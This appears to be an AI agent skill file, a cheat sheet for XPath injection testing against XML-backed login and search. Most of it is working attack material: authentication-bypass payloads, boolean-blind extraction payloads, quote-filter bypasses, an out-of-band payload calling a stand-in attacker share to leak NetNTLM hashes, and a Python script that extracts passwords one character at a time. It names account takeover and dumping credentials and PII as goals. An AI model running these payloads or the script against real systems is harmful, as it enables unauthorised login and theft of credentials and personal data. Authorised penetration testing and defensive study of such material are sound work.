---
name: xpath-injection
description: "XPath injection testing. Use when input builds an XPath query over XML (login against an XML user store, XML search) — aim for auth bypass and blind node extraction."
metadata:
  user-invocable: "true"
---

# XPath Injection

## Shortcut
On XML-backed login/search, inject XPath metacharacters to break out of the query. Try `' or '1'='1` and `*` for auth bypass. For data, boolean-blind extract node values char-by-char with `substring()` + `string-length()`. Out-of-band via `doc()` can leak files/NetNTLM.

## Detection
- Inject `'` or `' or '1'='1` into the username; a bypassed login or changed result = injectable.
- A malformed-XPath error on `'` hints at injection (then weaponize blind, don't depend on errors).
- False positives: generic "invalid" for `'`. Confirm with true-vs-false payload response differences.

## Payloads
Auth bypass / breakout:
```
' or '1'='1          ' or ''='          x' or 1=1 or 'x'='y
*                    //*                 x' or name()='username' or 'x'='y
' and count(/*)=1 and '1'='1
```
Blind extraction:
```
' and string-length(//user[1]/password)=8 and '1'='1       # length
' and substring(//user[1]/password,1,1)='a' and '1'='1      # char by char
substring(//user[userid=5]/username,2,1)=codepoints-to-string(65)
```
OOB (SSRF / NetNTLM leak):
```
' and doc('//attacker/share') and '1'='1
```

## Bypasses
- Quotes filtered -> use `codepoints-to-string()`/`concat()` to build strings without literal quotes.
- `name()`/`count()`/`position()` to enumerate structure when you can't guess node names.

## Escalation & Impact
- Auth bypass -> admin login. Blind extraction -> dump the whole XML store (credentials, PII) char-by-char -> ATO.
- Demonstrate by logging in without creds or extracting one credential node.

## Blind script
```python
import requests, string
flag=""
while True:
  for c in string.printable:
    r=requests.get(f"http://t?x=admin' and substring(//user/password,{len(flag)+1},1)='{c}")
    if "TRUE" in r.text: flag+=c; print(flag); break
  else: break
```

## Tools
- [xcat](https://github.com/orf/xcat) (automated XPath extraction), Burp Intruder.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XPATH%20Injection
- https://owasp.org/www-community/attacks/XPATH_Injection
